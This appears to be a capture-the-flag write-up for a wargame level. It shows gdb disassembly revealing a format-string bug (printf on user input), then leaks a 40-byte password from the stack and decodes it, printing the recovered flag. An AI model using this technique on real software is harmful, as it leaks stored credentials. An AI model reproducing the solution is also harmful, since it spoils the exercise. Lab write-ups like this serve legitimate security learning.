It also asks for user and password, so let's try same procedure as before.

gdb to check towards what it's checking the credentials

on gdb we see some fopen at start of the program.

We breakpoint there and check what are we opening.

```bash
disassemble main
b *0x00000000004008a8
n
x/s $rdi
0x400bb2:        "/home/users/level03/.pass"
```

So .pass file is being opened.

next to it we can see fread on this file.

Later on real password is being compared to the password, as we are debugging, we cannot open the file.

Continuing with code check, we can see those lines:

```bash
   0x0000000000400a96 <+642>:   lea    -0x70(%rbp),%rax
   0x0000000000400a9a <+646>:   mov    %rax,%rdi
   0x0000000000400a9d <+649>:   mov    $0x0,%eax
   0x0000000000400aa2 <+654>:   callq  0x4006c0 <printf@plt>
```
That's pointing printf(&input), where &input is rbp-70, were we stored username before.

```bash
   0x00000000004009cd <+441>:   lea    -0x70(%rbp),%rax
   0x00000000004009d1 <+445>:   mov    $0x64,%esi
   0x00000000004009d6 <+450>:   mov    %rax,%rdi
   0x00000000004009d9 <+453>:   callq  0x4006f0 <fgets@plt>
   0x00000000004009de <+458>:   lea    -0x70(%rbp),%rax
   0x00000000004009e2 <+462>:   mov    $0x400bf5,%esi
   0x00000000004009e7 <+467>:   mov    %rax,%rdi
   0x00000000004009ea <+470>:   callq  0x4006d0 <strcspn@plt>
   0x00000000004009ef <+475>:   movb   $0x0,-0x70(%rbp,%rax,1)
```

So, basically this printf is being vulnerable.

And with it, we can print stack, so basically we would simply mock input to print what we want from it.

We know the password is 40 bytes, so we would basically look for 5 consecutive pointers on printf.

we found:
```bash
0x756e505234376848 does not have access!
0x45414a3561733951 does not have access!
0x377a7143574e6758 does not have access!
0x354a35686e475873 does not have access!
0x48336750664b394d does not have access!
```

Now we have to revert them from hexa.

We now we are little endian, so basically we need to reverse every result.

```bash
echo 756e505234376848 | xxd -r -p | cat
unPR47hH
Hh74RPnu
```
```bash
echo 45414a3561733951 | xxd -r -p | cat
EAJ5as9Q
Q9sa5JAE
```
```bash
echo 377a7143574e6758 | xxd -r -p | cat
7zqCWNgX
XgNWCqz7
```
```bash
echo 354a35686e475873 | xxd -r -p | cat
5J5hnGXs
sXGnh5J5
```
```bash
echo 48336750664b394d | xxd -r -p | cat
H3gPfK9M
M9KfPg3H
```

so
```bash
Hh74RPnuQ9sa5JAEXgNWCqz7sXGnh5J5M9KfPg3H
```
